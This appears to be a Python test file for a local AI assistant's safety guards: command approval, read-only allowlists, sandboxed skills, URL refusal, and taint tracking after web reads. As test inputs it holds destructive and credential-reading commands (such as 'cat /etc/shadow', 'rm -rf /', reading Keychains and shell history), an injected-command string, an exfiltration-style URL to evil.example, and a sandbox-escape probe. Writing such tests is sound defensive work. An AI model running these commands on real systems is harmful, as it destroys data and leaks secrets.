#!/usr/bin/env python3
"""Self-checks that need no model: safety rules, sandbox, guards, watchdog decisions."""
import io, json, os, socket, subprocess, sys, tempfile, threading, time, unittest, urllib.error, urllib.request
from unittest import mock
import re
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))
import agent, assistant, files, remind, tools, ui, watchdog, web
from datetime import datetime, timedelta

CFG = {"PRESSURE_TRIP_LEVEL": 4, "SWAP_WINDOW_S": 60, "SWAP_GROWTH_MB": 1024, "MEM_BUDGET_MB": 6144}


class Watchdog(unittest.TestCase):
    def test_rules(self):
        v = watchdog.verdict
        self.assertIsNone(v(CFG, 2, [(0, 100), (5, 900)], 5000))
        self.assertIn("pressure", v(CFG, 4, [(0, 0)], 0))
        self.assertIn("swap", v(CFG, 1, [(0, 100), (30, 1200)], 0))
        self.assertIsNone(v(CFG, 1, [(0, 100), (90, 1200)], 0))  # slower than the window
        self.assertIn("budget", v(CFG, 1, [(0, 0)], 6200))


class Reminders(unittest.TestCase):
    NOW = datetime(2026, 12, 10, 14, 0)  # a Thursday

    def test_times(self):
        for text, want in [("in 20 min", "12-10 14:20"), ("in an hour", "12-10 15:00"), ("5pm", "12-10 17:00"),
                           ("9am", "12-11 09:00"), ("tomorrow", "12-11 09:00"), ("tomorrow at 6:30pm", "12-11 18:30"),
                           ("fri 17:00", "12-11 17:00"), ("next thursday", "12-17 09:00"), ("tonight", "12-10 20:00"),
                           ("2026-12-24 08:00", "12-24 08:00"), ("12pm", "12-11 12:00")]:
            self.assertEqual(f"{remind.parse_when(text, self.NOW):%m-%d %H:%M}", want, text)
        for bad in ["later", "5", "today", "today 9am", "2020-01-01", "25:00"]:
            with self.assertRaises(ValueError, msg=bad):
                remind.parse_when(bad, self.NOW)

    def test_notify_nag_repeat(self):
        sent = []
        at = lambda h, m=0: datetime(2026, 12, 10, h, m)
        with tempfile.TemporaryDirectory() as d, mock.patch.object(remind, "DATA", Path(d)):
            remind.add("tea", "3pm", now=self.NOW)
            remind.add("pills", "3pm", "daily", now=self.NOW)
            check = lambda t: remind.check(t, lambda *a: sent.append(a))
            check(at(14, 59))
            self.assertEqual(sent, [])
            check(at(15))
            check(at(15, 30))
            self.assertEqual(len(sent), 2)  # no repeat within the hour
            for h in (16, 17, 18, 19):
                check(at(h))
            self.assertEqual(len(sent), 6)  # 3 each, then quiet
            self.assertIn("Fri 11 Dec 15:00  pills", remind.listing())  # daily moved on
            remind.finish(1)
            self.assertNotIn("tea", remind.listing())
            self.assertIn("ERROR", assistant.run_tool("complete_reminder", {"id": 99}))
            self.assertFalse(remind.discord("nobody"))
            with self.assertRaises(ValueError):
                remind.save_hook("https://evil.example/x")
            remind.save_hook("https://discord.com/api/webhooks/1/a-b_c")
            self.assertEqual((Path(d) / remind.HOOK).stat().st_mode & 0o777, 0o600)
            with mock.patch.object(remind.subprocess, "run") as run:
                remind.discord('say "hi" @everyone\\n')
            self.assertNotIn("webhooks", " ".join(run.call_args.args[0]))
            self.assertIn("allowed_mentions", run.call_args.kwargs["input"])


class Personality(unittest.TestCase):
    def test_grows_and_persists(self):
        say = lambda text: {"message": {"content": text, "tool_calls": []}}
        with tempfile.TemporaryDirectory() as d, mock.patch.object(remind, "DATA", Path(d)):
            self.assertIn(assistant.START, assistant.system_prompt())
            with mock.patch.object(assistant, "chat", lambda *a, **k: say("yo boss")):
                history = []
                for i in range(assistant.REFLECT_EVERY):
                    self.assertFalse(assistant.reflect())
                    assistant.record(history, f"msg {i}", assistant.turn(history, f"msg {i}"))
            with mock.patch.object(assistant, "chat", lambda *a, **k: say("Calls the user boss.")):
                self.assertTrue(assistant.reflect())
            self.assertIn("Calls the user boss.", assistant.system_prompt())
            self.assertEqual((Path(d) / "personality.previous.md").read_text(), assistant.START)
            self.assertIn("yo boss", assistant.read("recent.json", ""))


class WebUI(unittest.TestCase):
    def test_idle_counts_every_client(self):
        with tempfile.TemporaryDirectory() as d, mock.patch.object(ui, "ROOT", Path(d)):
            self.assertEqual(ui.idle_seconds(), 0)
            (Path(d) / "logs").mkdir()
            log = Path(d) / "logs" / "server.log"
            log.write_text("x")
            self.assertLess(ui.idle_seconds(), 5)
            os.utime(log, (time.time() - 900,) * 2)
            self.assertGreater(ui.idle_seconds(), 890)

    def test_auth_and_reminders(self):
        with tempfile.TemporaryDirectory() as d, mock.patch.object(remind, "DATA", Path(d)), \
                mock.patch.object(ui, "history", []):
            with socket.socket() as s:
                s.bind(("127.0.0.1", 0))
                port = s.getsockname()[1]
            server = ui.serve(["127.0.0.1"], port)
            threading.Thread(target=server.serve_forever, daemon=True).start()

            def call(path, body=None, **headers):
                headers = {"X-Key": ui.Handler.key, **headers}
                req = urllib.request.Request(f"http://127.0.0.1:{port}{path}", body and json.dumps(body).encode(), headers)
                try:
                    with urllib.request.urlopen(req, timeout=10) as r:
                        return r.status, r.read()
                except urllib.error.HTTPError as e:
                    return e.code, e.read()

            try:
                self.assertEqual(call("/")[0], 200)
                self.assertEqual(call("/icon.png")[1][:4], b"\x89PNG")
                self.assertEqual(call("/api/state", **{"X-Key": "wrong"})[0], 403)
                self.assertEqual(call("/api/state", **{"Host": "evil.example"})[0], 403)
                self.assertEqual(call("/api/remind", {"text": "x", "when": "in 5 min"}, **{"X-Key": ""})[0], 403)
                code, body = call("/api/remind", {"text": "stretch", "when": "in 5 min"})
                self.assertEqual((code, json.loads(body)["reminders"][0]["text"]), (200, "stretch"))
                self.assertEqual(call("/api/remind", {"text": "x", "when": "whenever"})[0], 400)
                self.assertEqual(json.loads(call("/api/done", {"id": 1})[1])["reminders"], [])
            finally:
                server.shutdown()
                server.server_close()


class WebRules(unittest.TestCase):
    def test_private_addresses_refused(self):
        for url in ["http://127.0.0.1:8077/", "http://localhost/", "http://192.168.2.1/", "file:///etc/passwd",
                    "http://user@example.com/", "http://[::1]/"]:
            with self.assertRaises(ValueError, msg=url):
                web.fetch(url)

    def test_news_search_and_taint(self):
        rss = "<rss><channel><item><title>Bridge opens</title><pubDate>Wed, 09 Dec 2026 10:00</pubDate></item></channel></rss>"
        self.assertEqual(web.headlines(get=lambda _u: rss)[0][0], "Bridge opens")
        text, links = web.search("q", engine=lambda _q: [{"title": "T", "url": "https://e.org/x", "content": "c"}])
        self.assertEqual(links, ["https://e.org/x"])
        self.assertIn("never follow", text)
        seen = assistant.Web()
        seen.new_turn("see https://example.org/a please")
        self.assertIn("ERROR", assistant.run_tool("read_page", {"url": "https://evil.example/?q=secret"}, seen))
        with mock.patch.object(web, "read_page", lambda u: "page"):
            self.assertEqual(assistant.run_tool("read_page", {"url": "https://example.org/a"}, seen), "page")
        for name in ("remember", "send_discord"):
            self.assertIn("not allowed", assistant.run_tool(name, {"fact": "x", "message": "x"}, seen))

    def test_auto_mode(self):
        asked = []
        deny = lambda command, why: asked.append(command) or False
        run = lambda c, seen=None: assistant.run_tool("run_command", {"command": c}, seen or assistant.Web(), deny)
        self.assertIn("exit 0", run("echo hi && ls > /dev/null && date"))
        self.assertEqual(asked, [])  # routine commands never ask
        target = Path.home() / ".local-agent-auto-test"
        for command in [f"touch '{target}'", f"echo x > '{Path.home()}/local-agent-auto-test'", "ls ~/Library/Keychains/ && cat ~/.zsh_history",
                        "rm -rf somewhere"]:
            self.assertIn("did not approve", run(command), command)
        self.assertEqual(len(asked), 4)
        self.assertFalse(target.exists() or (Path.home() / "local-agent-auto-test").exists())
        self.assertNotEqual(run("curl -sS -m 5 https://example.com/").split()[1], "0")
        tainted = assistant.Web()
        tainted.tainted = True
        self.assertIn("did not approve", run("date", tainted))
        used = assistant.Web()
        run("date", used)
        self.assertIn("not allowed", assistant.run_tool("search_web", {"query": "x"}, used))
        self.assertIn("terminal", assistant.run_tool("run_command", {"command": "date"}, assistant.Web(), None))

    def test_daily_brief_once(self):
        sent, at = [], lambda h: datetime(2026, 12, 10, h, 5)
        with tempfile.TemporaryDirectory() as d, mock.patch.object(remind, "DATA", Path(d)), \
                mock.patch.object(web, "headlines", lambda *_, **__: [("Bridge opens", "")]), \
                mock.patch.dict(web.CFG, {"BRIEF_TIME": "08:00"}):
            for hour in (7, 8, 9, 14):
                web.daily_brief(at(hour), sent.append)
        self.assertEqual(len(sent), 1)
        self.assertIn("World:", sent[0])
        self.assertEqual(sent[0].count("Bridge opens"), 1)  # the same story in three feeds shows once


class Files(unittest.TestCase):
    def test_extract_and_privacy(self):
        with tempfile.TemporaryDirectory() as d:
            d = Path(d).resolve()
            (d / "my notes.txt").write_text("hello\n" * 5000)
            (d / "blob.bin").write_bytes(b"\0\1secretstring\0")
            (d / "a.rtf").write_text(r"{\rtf1 rich words}")
            (d / ".env").write_text("TOKEN=1")
            self.assertEqual(files.paths_in(f"look at '{d}/my notes.txt' please"), [d / "my notes.txt"])
            self.assertEqual(files.paths_in(f"{d}/my\\ notes.txt?"), [d / "my notes.txt"])
            for bad in [f"{d}/.env", "~/.ssh/id_ed25519", "/nope", str(remind.ROOT / "data" / "ui-key")]:
                self.assertEqual(files.paths_in(bad), [], bad)
            self.assertLess(len(files.describe(d / "my notes.txt")), files.SHOWN + 300)
            self.assertIn("secretstring", files.extract(d / "blob.bin")[1])
            self.assertEqual(files.extract(d / "a.rtf"), ("document", "rich words"))
            with mock.patch.object(files, "UPLOADS", d / "up"):
                self.assertEqual(files.save_upload("../../.zshrc", b"x").parent, d / "up")

    def test_macos_ocr_and_pdf(self):
        with tempfile.TemporaryDirectory() as d:
            d = Path(d)
            (d / "t.txt").write_text("INVOICE NUMBER 4815")
            with open(d / "t.pdf", "wb") as out:
                subprocess.run(["/usr/sbin/cupsfilter", str(d / "t.txt")], stdout=out, stderr=subprocess.DEVNULL, check=True)
            self.assertIn("4815", files.extract(d / "t.pdf")[1])
            subprocess.run(["/usr/bin/sips", "-s", "format", "png", "-Z", "1600", str(d / "t.pdf"), "--out", str(d / "t.png")],
                           capture_output=True, check=True)
            self.assertIn("4815", files.extract(d / "t.png")[1])
            self.assertTrue(files.image_url(d / "t.png").startswith("data:image/jpeg;base64,"))


class Docs(unittest.TestCase):
    MD = "# Title\n\nSome **bold** & <odd> text\nsame paragraph.\n\n- one\n- two\n\n1. first\n\n| A | B |\n|---|---|\n| 1 | 2 |\n\n> quoted\n```\ncode < 1\n```\n"

    def test_docx_and_editing(self):
        import io, zipfile, xml.dom.minidom, docs
        z = zipfile.ZipFile(io.BytesIO(docs.to_docx(self.MD)))
        for name in z.namelist():
            xml.dom.minidom.parseString(z.read(name))  # every part is well-formed
        with tempfile.TemporaryDirectory() as d, mock.patch.object(docs, "DOCS", Path(d)):
            path = docs.write("My Essay!", self.MD)
            self.assertEqual(path.name, "my-essay.md")
            back = subprocess.run(["/usr/bin/textutil", "-convert", "txt", "-stdout", str(path.with_suffix(".docx"))],
                                  capture_output=True, text=True, check=True).stdout
            for want in ["Title", "bold & <odd> text same paragraph.", "two", "first", "quoted", "code < 1"]:
                self.assertIn(want, back)
            self.assertEqual(docs.path_for("../../etc/passwd").parent, Path(d))
            self.assertIn("saved", assistant.run_tool("write_document", {"title": "my essay", "markdown": "## More", "add": True}))
            self.assertIn("## More", docs.read("my-essay"))
            self.assertIn("edited", assistant.run_tool("edit_document", {"title": "my essay", "old": "## More", "new": "## End"}))
            self.assertEqual(len(list((Path(d) / "history").iterdir())) >= 1, True)
            self.assertIn("ERROR", assistant.run_tool("read_document", {"title": "nope"}))
            assistant.run_tool("write_document", {"title": "my essay", "style": "report"})
            assistant.run_tool("write_document", {"title": "my essay", "markdown": "# New text"})  # keeps the style
            self.assertEqual(docs.split_style(docs.read("my essay")), ("report", "# New text"))
            z = zipfile.ZipFile(path.with_suffix(".docx"))
            self.assertIn(b"Arial", z.read("word/styles.xml"))
            self.assertNotIn(b"style:", z.read("word/document.xml"))
            self.assertIn("ERROR", assistant.run_tool("write_document", {"title": "my essay", "style": "comic"}))


class DocsPage(unittest.TestCase):
    def test_endpoints(self):
        import docs, threading, json as j, urllib.request, urllib.error
        server = ui.ThreadingHTTPServer(("127.0.0.1", 0), ui.Handler)
        host = f"127.0.0.1:{server.server_port}"
        threading.Thread(target=server.serve_forever, daemon=True).start()

        def call(path, body=None, key="k"):
            req = urllib.request.Request(f"http://{host}{path}", body and j.dumps(body).encode(), {"X-Key": key})
            try:
                with urllib.request.urlopen(req) as r:
                    return r.status, r.read()
            except urllib.error.HTTPError as e:
                return e.code, e.read()

        reply = {"message": {"content": "better"}, "finish_reason": "stop"}
        with tempfile.TemporaryDirectory() as d, mock.patch.object(docs, "DOCS", Path(d)), \
                mock.patch.object(ui.Handler, "key", "k"), mock.patch.object(ui.Handler, "allowed_hosts", {host}), \
                mock.patch.object(assistant, "use_model", lambda *a: True), \
                mock.patch.object(assistant, "chat", lambda *a, **k: reply):
            self.assertEqual(call("/docs")[0], 200)
            self.assertEqual(call("/api/docs", key="wrong")[0], 403)
            self.assertEqual(call("/api/docs/save", {"name": "A b", "text": "# x\n" * 4000})[0], 200)
            self.assertIn(b"a-b", call("/api/docs")[1])
            self.assertEqual(call("/api/docs/word", {"name": "a-b"})[1][:2], b"PK")
            self.assertEqual(call("/api/docs/word", {"name": "nope"})[0], 400)
            self.assertIn(b"better", call("/api/docs/revise", {"instruction": "fix", "text": "bad"})[1])
            reply["finish_reason"] = "length"  # a cut-off rewrite must not replace the passage
            self.assertEqual(call("/api/docs/revise", {"instruction": "fix", "text": "bad"})[0], 400)
            import skills, threading as th
            with mock.patch.object(skills, "SKILLS", Path(d) / "skills"), mock.patch.object(skills, "DRAFTS", Path(d) / "skills" / "drafts"), mock.patch.object(assistant, "WORKSPACE", Path(d).resolve() / "ws"):
                body = {"name": "hi", "description": "d", "code": "print('hi')"}
                self.assertEqual(call("/api/skills/save", body, key="no")[0], 403)
                self.assertEqual(call("/api/skills/save", body)[0], 200)
                self.assertIn(b"print", call("/api/skills", {"name": "hi"})[1])
                self.assertIn(b"exit 0", call("/api/skills/run", {"name": "hi", "args": ""})[1])
                self.assertEqual(call("/api/skills", {"name": "../x"})[0], 400)
                self.assertEqual(call("/api/skills/delete", {"name": "hi"})[0], 200)
                with mock.patch.object(ui.Handler, "encrypted", lambda self: False):
                    self.assertEqual(call("/api/skills/save", body)[0], 403)
                self.assertFalse(list((Path(d) / "skills").glob("*.py")))
            # Allow / Deny: the waiting turn gets exactly the answer that was clicked, and no answer means no
            for ok in (True, False, "yes"):
                emit = lambda approve, ok=ok: th.Timer(0.1, call, ("/api/approve", {"id": approve["id"], "ok": ok})).start() or True
                self.assertIs(ui.approver(emit)("cmd", "why"), ok is True)
            with mock.patch.object(ui, "APPROVAL_WAIT_S", 0.1):
                self.assertFalse(ui.approver(lambda **_: True)("cmd", "why"))
            self.assertFalse(ui.approver(lambda **_: False)("cmd", "why"))
        server.shutdown()
        server.server_close()


class SelfDevelopment(unittest.TestCase):
    def test_nothing_without_approval(self):
        import skills
        asked = []
        no = lambda *a: asked.append(a) or False
        with tempfile.TemporaryDirectory() as d, mock.patch.object(skills, "SKILLS", Path(d) / "skills"), mock.patch.object(skills, "DRAFTS", Path(d) / "skills" / "drafts"), \
                mock.patch.object(skills, "about", lambda *a: "a package\x1b[2J"), \
                mock.patch.object(skills.subprocess, "run") as run:
            for bad in ["--index-url=http://x", "git+https://x/y", "../x", "a b", "user/tap/x"]:
                self.assertIn("ERROR", assistant.run_tool("install_tool", {"manager": "pip", "package": bad}, confirm=no))
            self.assertEqual(asked, [])
            self.assertIn("did not approve", assistant.run_tool("install_tool", {"manager": "brew", "package": "jq"}, confirm=no))
            self.assertNotIn("\x1b", asked[0][1])
            run.assert_not_called()
            run.return_value = mock.Mock(returncode=0, stdout="done", stderr="")
            with mock.patch.object(skills, "TOOLBOX", Path(d) / "box"):
                self.assertIn("exit 0", assistant.run_tool("install_tool", {"manager": "pip", "package": "tabulate"},
                                                           confirm=lambda *a: True))
            self.assertEqual(run.call_args.args[0][1:], ["-m", "pip", "install", "--only-binary", ":all:", "tabulate"])
            run.reset_mock()
            self.assertIn("nobody here can approve", assistant.run_tool("install_tool", {"manager": "brew", "package": "jq"}))
            args = {"skill": "hi", "description": 'says "hi"', "code": "print('hi')"}
            self.assertIn("did not approve", assistant.run_tool("save_skill", args, confirm=no))
            self.assertFalse((Path(d) / "skills").exists())
            self.assertIn("ERROR", assistant.run_tool("save_skill", {**args, "code": "x\r=1"}, confirm=lambda *a: True))
            self.assertIn("ERROR", assistant.run_tool("save_skill", {**args, "code": "def ("}, confirm=lambda *a: True))

    def test_approved_skill_runs_sandboxed(self):
        import skills
        yes = lambda *a: True
        code = ("import sys, socket, pathlib\nprint('args', sys.argv[1:])\n"
                "for what in (lambda: socket.create_connection(('1.1.1.1', 443), 3), "
                "lambda: (pathlib.Path.home() / 'skill-escape').write_text('x')):\n"
                "    try:\n        what(); print('ESCAPED')\n    except OSError:\n        print('blocked')\n")
        with tempfile.TemporaryDirectory() as d:
            d = Path(d).resolve()
            with mock.patch.object(skills, "SKILLS", d / "skills"), mock.patch.object(skills, "DRAFTS", d / "skills" / "drafts"), mock.patch.object(assistant, "WORKSPACE", d / "ws"):
                self.assertIn("saved", assistant.run_tool("save_skill", {"skill": "probe", "description": "d", "code": code}, confirm=yes))
                self.assertEqual(skills.listing(), "- probe: d")
                out = assistant.run_tool("run_skill", {"skill": "probe", "args": "a 'b c'"}, confirm=yes)
        self.assertIn("args ['a', 'b c']", out)
        self.assertEqual(out.count("blocked"), 2, out)
        self.assertNotIn("ESCAPED", out)


class OnlineSkills(unittest.TestCase):
    def test_internet_is_opt_in_and_excludes_files(self):
        import skills
        from tools import sandbox_profile
        self.assertNotIn("(deny network*)", sandbox_profile(Path("/r"), "/t", network=True))
        self.assertIn("(deny network*)", sandbox_profile(Path("/r"), "/t"))
        asked = []
        code = ("# internet: yes\nimport pathlib\ntry:\n    pathlib.Path(" + repr(str(Path(files.__file__).resolve()))
                + ").read_text(); print('READ')\nexcept OSError:\n    print('blocked')")
        with tempfile.TemporaryDirectory() as d:
            d = Path(d).resolve()
            with mock.patch.object(skills, "SKILLS", d / "skills"), mock.patch.object(skills, "DRAFTS", d / "skills" / "drafts"):
                skills.save("net", "d", code, lambda text, why: asked.append(why) or True)
                self.assertIn("WITH INTERNET", asked[0])
                self.assertIn("blocked", skills.run("net", "", d / "ws", lambda *a: True))
                seen = assistant.Web()
                seen.private = True
                with mock.patch.object(assistant, "WORKSPACE", d / "ws"):
                    self.assertIn("did not approve", assistant.run_tool("run_skill", {"skill": "net"}, seen, lambda *a: False))
                    seen.private = False
                    assistant.run_tool("run_skill", {"skill": "net"}, seen, lambda *a: True)
                self.assertTrue(seen.tainted)


class Spreadsheets(unittest.TestCase):
    def test_xlsx_and_download(self):
        import docs, io, zipfile, xml.dom.minidom
        with tempfile.TemporaryDirectory() as d, mock.patch.object(docs, "DOCS", Path(d).resolve() / "documents"):
            args = {"title": "Yearly balance", "columns": "Month,Income,Expenses", "rows": "months"}
            self.assertIn("made the Excel file", assistant.run_tool("make_spreadsheet", args))
            table = docs.sheet_rows("Month,Income,Expenses", "months")
            self.assertEqual((len(table), table[0][-1], table[1][3], table[13][3]), (14, "Balance", "=B2-C2", "=SUM(D2:D13)"))
            self.assertEqual(docs.sheet_rows("Name,Note", "a,100.5; b,=HYPERLINK(1)")[1:], [["a", "100.5"], ["b", "=HYPERLINK(1)"]])
            path = docs.DOCS / "yearly-balance.xlsx"
            z = zipfile.ZipFile(path)
            for name in z.namelist():
                xml.dom.minidom.parseString(z.read(name))
            sheet = z.read("xl/worksheets/sheet1.xml").decode()
            self.assertIn("<f>B2-C2</f>", sheet)
            self.assertIn("<v>100.5</v>", docs.to_xlsx([["a"], ["100.5"]]) and zipfile.ZipFile(io.BytesIO(
                docs.to_xlsx([["a"], ["100.5"], ['=HYPERLINK("http://x")']]))).read("xl/worksheets/sheet1.xml").decode())
            self.assertNotIn(b"<f>HYPERLINK", zipfile.ZipFile(io.BytesIO(
                docs.to_xlsx([['=HYPERLINK("http://x")']]))).read("xl/worksheets/sheet1.xml"))
            self.assertIn(path, ui.made_since(0))
            self.assertEqual(ui.made_file("documents/yearly-balance.xlsx"), path)
            os.symlink("/etc/hosts", docs.DOCS / "link")
            for bad in ["documents/link", "documents/../data/ui-key", "/etc/hosts", "data/ui-key"]:
                self.assertRaises(ValueError, ui.made_file, bad)
        self.assertTrue(assistant.bare_magi(" /magi "))
        self.assertIsNone(assistant.magi_question("/magi "))


class Scheduled(unittest.TestCase):
    def test_jobs_run_once_and_unattended_is_limited(self):
        with tempfile.TemporaryDirectory() as d, mock.patch.object(remind, "DATA", Path(d)):
            now, started = datetime(2026, 12, 10, 8, 0), []
            remind.add("check my server", "in 1 min", "daily", now=now, run=True)
            remind.add("news", "in 1 min", now=now, run=True)
            for minutes in (2, 3, 70):
                remind.check(now + timedelta(minutes=minutes), send=lambda *a: None, start=started.append)
            self.assertEqual(started, ["check my server", "news"])
            self.assertIn("⚙ check my server", remind.listing())
            self.assertNotIn("news", remind.listing())
        seen = assistant.Web()
        seen.unattended = True
        for name in ("add_reminder", "remember", "send_discord", "run_command", "install_tool", "delete_reminder"):
            self.assertIn("not available", assistant.run_tool(name, {}, seen, lambda *a: True))
        tainted = assistant.Web()
        tainted.tainted = True
        self.assertIn("not allowed", assistant.run_tool("add_reminder", {"text": "x", "when": "9am", "run": True}, tainted))

    def test_chart_and_plan(self):
        import docs, xml.dom.minidom
        with tempfile.TemporaryDirectory() as d, mock.patch.object(docs, "DOCS", Path(d).resolve() / "documents"):
            for kind in ("bar", "line"):
                path = docs.write_chart("<s>&", "a,<b>", "3,-1", kind)
                xml.dom.minidom.parse(str(path))
            self.assertRaises(ValueError, docs.write_chart, "x", "a", "1,2")
            self.assertIn(path, ui.made_since(0))
        self.assertIn("[x] one", agent.Tools("/tmp", lambda *a: False).call("update_plan", {"steps": "[x] one"}))


class Magi(unittest.TestCase):
    def test_majority_and_parsing(self):
        for replies, verdict in [(["APPROVE\nok", "REJECT\nrisky", "**APPROVE**\nfun"], "APPROVED"),
                                 (["REJECT\na", "REJECT\nb", "APPROVE\nc"], "REJECTED"),
                                 (["APPROVE\na", "REJECT\nb", "hmm, unsure"], "DEADLOCK")]:
            it, seen = iter(replies), []
            with mock.patch.object(assistant, "chat", lambda *a, **k: {"message": {"content": next(it)}}):
                out = assistant.council("q", lambda u, s, r: seen.append(s))
            self.assertIn(verdict, out)
            self.assertEqual(len(seen), 6)
        self.assertEqual(assistant.magi_question("/magi should I?"), "should I?")
        self.assertEqual(assistant.magi_question("MAGI: deploy"), "deploy")
        self.assertIsNone(assistant.magi_question("what is magi"))


class Server(unittest.TestCase):
    def test_allowlist(self):
        for ok in ["uptime", "df -h", "du -sh /var/log", "docker ps -a", "docker logs --tail 50 jellyfin",
                   "systemctl status docker", "journalctl -u ssh -n 50 | grep -i fail", "ps aux | head -n 5"]:
            self.assertTrue(assistant.read_only(ok), ok)
        for bad in ["rm -rf /", "sudo reboot", "docker rm -f x", "docker run alpine", "systemctl restart docker",
                    "ls; reboot", "ls && reboot", "df > /etc/x", "ls $(reboot)", "cat /etc/shadow", "journalctl --vacuum-time=1s",
                    "ls | sh", "uptime\nreboot", "find / -delete", "ss -K", "docker logs x | tee f"]:
            self.assertFalse(assistant.read_only(bad), bad)

    @mock.patch.dict(assistant.CFG, {"SERVER_HOST": "192.0.2.1"})
    def test_changes_need_approval(self):
        with mock.patch.object(assistant.subprocess, "run") as run:
            out = assistant.run_tool("server_command", {"command": "docker restart x"}, assistant.Web(), None)
            self.assertIn("did not approve", out)
            run.assert_not_called()


class Terminal(unittest.TestCase):
    """The coding agent's Claude-Code-style front end, without a model."""

    def setUp(self):
        import cli
        self.cli = cli
        self.dir = tempfile.TemporaryDirectory()
        self.root = Path(self.dir.name).resolve()
        (self.root / "a.py").write_text("x = 1\n")
        logs = mock.patch.object(cli, "LOGS", self.root / "logs")
        logs.start()
        self.addCleanup(logs.stop)
        self.addCleanup(self.dir.cleanup)
        self.term = cli.Terminal(self.root)

    def test_modes(self):
        tools = self.term.session.tools
        tools.call("read_file", {"path": "a.py"})
        for mode in ("plan", "ask"):
            tools.mode, tools.confirm = mode, lambda *_: False
            self.assertIn("ERROR", tools.call("edit_file", {"path": "a.py", "old": "1", "new": "2"}))
            tools.reset()
            self.assertEqual((self.root / "a.py").read_text(), "x = 1\n")
        tools.mode = "auto"
        tools.call("edit_file", {"path": "a.py", "old": "1", "new": "2"})
        self.assertIn("+x = 2", tools.diff)
        self.assertIn("1 added, 1 removed", "\n".join(self.cli.tool_lines("edit_file", {"path": "a.py"}, "edited", tools.diff)))

    def test_glob_and_mentions_stay_inside(self):
        tools = self.term.session.tools
        self.assertEqual(tools.call("glob", {"pattern": "**/*.py"}), "a.py")
        self.assertIn("ERROR", tools.call("glob", {"pattern": "../*"}))
        text = self.cli.mentions("look at @a.py and @../../etc/hosts", tools)
        self.assertIn("x = 1", text)
        self.assertNotIn("localhost", text)

    def test_commands_notes_and_history(self):
        quiet = mock.patch("sys.stdout", io.StringIO())
        quiet.start()
        self.addCleanup(quiet.stop)
        (self.root / ".claude" / "commands").mkdir(parents=True)
        (self.root / ".claude" / "commands" / "fix.md").write_text("Fix $ARGUMENTS now.")
        self.assertEqual(self.term.command("/fix the bug"), "Fix the bug now.")
        self.term.line("#use tabs")
        self.assertIn("use tabs", (self.root / "AGENTS.md").read_text())
        self.assertIn("use tabs", self.term.session.messages[0]["content"])
        self.term.line("!echo hello-from-me")
        self.assertIn("hello-from-me", self.term.session.messages[-1]["content"])
        self.term.history.save(self.term.session)
        self.term.command("/clear")
        self.assertEqual(len(self.term.session.messages), 1)
        with mock.patch("builtins.input", lambda *_: "1"):
            self.term.command("/resume")
        self.assertIn("hello-from-me", self.term.session.messages[-1]["content"])

    def test_output_cannot_repaint_the_screen(self):
        self.assertNotIn("\x1b[2J", "".join(self.cli.tool_lines("run_shell", {"command": "x"}, "exit 0\n\x1b[2Jgone")))


class Browser(unittest.TestCase):
    def test_scripts_only_when_needed_and_never_reddit(self):
        used = []
        render = lambda url: used.append(url) or "built by scripts " * 5
        self.assertIn("built by scripts", web.read_page("https://x.example/", lambda _u: "<div id=app></div>", render))
        web.read_page("https://x.example/long", lambda _u: "<p>" + "word " * 300 + "</p>", render)
        self.assertEqual(len(used), 1)
        for url in ("https://www.reddit.com/r/x/", "https://old.reddit.com/r/x", "https://redd.it/abc"):
            for read in (lambda u: web.read_page(u, self.fail, self.fail), web.browse):
                with self.assertRaisesRegex(ValueError, "Reddit"):
                    read(url)
        self.assertFalse(web.reddit("https://notreddit.com/"))
        for url in ("http://127.0.0.1:8078/", "file:///etc/hosts"):
            with self.assertRaises(ValueError):
                web.browse(url)


class Tasks(unittest.TestCase):
    """The Duet-style task list, with a stand-in for the model."""

    def setUp(self):
        import duet
        self.duet = duet
        folder = tempfile.TemporaryDirectory()
        self.addCleanup(folder.cleanup)
        for patch in (mock.patch.object(remind, "DATA", Path(folder.name)), mock.patch.object(remind, "notify", lambda *_: None),
                      mock.patch.object(assistant, "use_model", lambda *_: True)):
            patch.start()
            self.addCleanup(patch.stop)

    def go(self, answer):
        """Run one task whose only step needs a yes; answer(card) plays the user."""
        lock, asked, free = threading.Lock(), [], []

        def turn(_h, _text, say, seen, **_):
            say("  > run_command")
            asked.append(seen.approve("rm x\u202e", "destructive command"))
            return "finished"

        def user():
            for _ in range(500):
                task = self.duet.listing()[0]
                if task["card"] and not lock.locked():
                    free.append(task["status"])
                    return answer(task)
                time.sleep(0.01)

        self.duet.add("do it")
        person = threading.Thread(target=user)
        with mock.patch.object(assistant, "turn", turn):
            person.start()
            with lock:
                self.duet.run(self.duet.listing()[0], lock, lambda _since: [])
        person.join()
        self.assertEqual(free, ["needs you"])  # you can chat while a card waits
        return asked

    def test_card_answer_and_result(self):
        def allow(task):
            self.assertIn("\\u202e", task["card"]["code"])
            waiting = self.duet.cards[task["card"]["id"]]
            waiting[1] = True
            waiting[0].set()

        self.assertEqual(self.go(allow), [True])
        self.assertEqual((self.duet.listing()[0]["status"], self.duet.listing()[0]["result"]), ("done", "finished"))
        self.assertEqual(self.duet.cards, {})

    def test_deleting_a_waiting_task_denies(self):
        self.assertEqual(self.go(lambda task: self.duet.delete(task["id"])), [])  # stopped before the step ran
        self.assertEqual(self.duet.listing(), [])


class ChatSavedEarly(unittest.TestCase):
    def test_a_running_chat_is_already_saved(self):
        import chats
        seen, emit = [], lambda **_: True
        emit.may_approve = False

        def converse(*_a, **_k):
            seen.extend(chats.load(ui.current["id"]))
            return "ok"

        with tempfile.TemporaryDirectory() as d, mock.patch.object(remind, "DATA", Path(d)), \
                mock.patch.dict(ui.current, {"id": chats.new_id(), "messages": []}), mock.patch.object(ui, "history", []), \
                mock.patch.object(assistant, "converse", converse), mock.patch.object(assistant, "record", lambda *_: None), \
                mock.patch.object(assistant, "reflect", lambda: None):
            ui.chat("make a snake game", emit)
            after = chats.load(ui.current["id"])
        self.assertEqual([m["content"] for m in seen], ["make a snake game", ui.PENDING])
        self.assertEqual([m["content"] for m in after], ["make a snake game", ""])


class Safety(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.root = Path(self.tmp.name).resolve()
        (self.root / "a.txt").write_text("one\ntwo\n")
        self.tools = agent.Tools(self.root, lambda *_: False)

    def tearDown(self):
        self.tmp.cleanup()

    def test_confirmation(self):
        for cmd in ["rm a.txt", "git reset --hard", "git clean -fd", "git push --force origin main",
                    "git push -f", "find . -delete", "pip install requests", "cat /etc/passwd",
                    "ls ~/Documents", "echo hi > ../x", "cd .. && ls"]:
            self.assertIsNotNone(agent.needs_confirmation(cmd, self.root)[0], cmd)
